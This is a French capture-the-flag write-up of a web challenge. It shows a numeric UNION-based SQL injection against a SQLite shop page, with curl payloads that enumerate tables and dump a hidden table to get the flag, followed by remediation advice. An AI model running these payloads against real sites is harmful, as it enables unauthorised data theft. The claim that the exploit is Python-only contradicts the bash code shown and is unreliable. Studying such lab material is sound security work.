---
title: "HackTheWeb CTF 2026 : Boxed (Web, SQLi)"
description: "Une injection UNION numérique atteignant une table cachée internal_skus."
date: 2026-12-10 16:40:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, sqli, union, sqlite]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Injection SQL (UNION, SQLite) |
| **Difficulté** | Facile (100 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{a788afaaf5241d299b813cde8045567a}` |
| **Résolu par** | **0xR3v3ng3r** |

---

![Boxed : aperçu](/assets/img/posts/hacktheweb/hacktheweb-boxed-01-brief.svg){: .shadow .rounded-10 }


### Injection SQL (numérique, UNION) et table cachée

**Présentation.** Boxed est la boutique en ligne « Guildhall Games ». Chaque jeu a sa fiche
produit chargée par un numéro d'article dans l'URL. Briefing : *« That lookup trusts the number
more than it should. Find what they haven't announced yet. »* - le paramètre est injectable et il
y a un produit non publié à trouver.

**Reconnaissance.** La page d'accueil liste 10 produits via `/game.php?id=1` … `/game.php?id=10`.
Au-delà de 10, la fiche affiche « We couldn't find that game. » L'énumération simple ne révèle
donc aucun produit caché : la piste est l'injection.

**Détection de l'injection.** On teste le comportement du paramètre `id` :

```bash
g(){ curl -s -G "$BASE/game.php" --data-urlencode "id=$1" | grep -oE '<h1[^>]*>[^<]*' | head -1; }
g "1"            # Brass: Birmingham
g "2-1"          # Brass: Birmingham   <-- 2-1 est évalué en SQL => 1
g "0 OR 1=1"     # Brass: Birmingham   <-- renvoie la 1re ligne
g "1 AND 1=2"    # (vide)              <-- condition fausse => aucune ligne
```

`2-1` renvoie le produit #1 et `0 OR 1=1` renvoie une ligne : le paramètre est injecté **dans un
contexte numérique SQL**. La liste publique n'affiche que 10 produits car la requête filtre
vraisemblablement sur `published = 1` ; on neutralise ce filtre en commentant la fin de la requête
avec `-- -`.

**Cartographie.** Nombre de colonnes via `ORDER BY` :

```bash
for n in 5 6 7 8; do
  echo -n "ORDER BY $n: "; curl -s -G "$BASE/game.php" --data-urlencode "id=1 ORDER BY $n-- -" \
    | grep -c "Brass"
done
# 7 -> 1 (OK), 8 -> 0 (erreur)  => 7 colonnes
```

La colonne 2 est reflétée dans le `<h1>`. On liste les tables (base SQLite) :

```bash
curl -s -G "$BASE/game.php" --data-urlencode \
 "id=0 UNION SELECT 1,(SELECT group_concat(name,',') FROM sqlite_master WHERE type='table'),3,4,5,6,7-- -" \
 | grep -oE '>[a-z_,]{4,}<'
# >games,internal_skus<
```

La table **`internal_skus`** est « ce qu'ils n'ont pas encore annoncé ». Son schéma :

```bash
curl -s -G "$BASE/game.php" --data-urlencode \
 "id=0 UNION SELECT 1,(SELECT sql FROM sqlite_master WHERE name='internal_skus'),3,4,5,6,7-- -" \
 | grep -oE '<h1[^>]*>.*</h1>'
# CREATE TABLE internal_skus ( id INTEGER PRIMARY KEY, codename TEXT, sku TEXT )
```

**Exploitation.** On exfiltre le contenu :

```bash
curl -s -G "$BASE/game.php" --data-urlencode \
 "id=0 UNION SELECT 1,(SELECT group_concat(codename||'='||sku,' | ') FROM internal_skus),3,4,5,6,7-- -" \
 | grep -oE 'WEBVERSE\{[^}]*\}'
# vendor-portal-key=WEBVERSE{...}
```

**Exploit.** Le code ci-dessus constitue l'exploit complet de ce challenge (bibliotheque standard de Python uniquement).

**Flag :** `WEBVERSE{a788afaaf5241d299b813cde8045567a}`

**Logique de la faille.** Le code construit sa requête par concaténation de chaîne, du type
`"SELECT ... FROM games WHERE id = " + request.args["id"] + " AND published = 1"`. Comme la valeur
n'est ni castée en entier ni liée en paramètre, l'attaquant contrôle une portion de la syntaxe SQL :
il peut ajouter `UNION SELECT` pour lire n'importe quelle table et `-- -` pour supprimer le filtre
`published`. Le fait que le développeur ait « caché » un produit via un simple booléen `published`
et une table annexe ne protège rien : dès qu'une injection existe, toute la base est lisible, y
compris les tables qui ne sont jamais censées être exposées côté client (ici les SKU internes).

**Remédiation.** Utiliser systématiquement des **requêtes paramétrées** : `cur.execute("SELECT ...
FROM games WHERE id = ? AND published = 1", (id,))`, en castant au préalable `id` en entier et en
rejetant toute valeur non numérique. Les données ne doivent jamais être concaténées dans la chaîne
SQL, pas même un « simple » identifiant. En défense en profondeur : donner au compte applicatif des
droits minimaux (lecture seule, et surtout pas d'accès aux tables internes depuis le même rôle),
appliquer le principe du moindre privilège sur le schéma, et ne pas s'appuyer sur un flag
`published` manipulable comme unique barrière de confidentialité.


![Boxed : exécution](/assets/img/posts/hacktheweb/hacktheweb-boxed-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **0xR3v3ng3r***
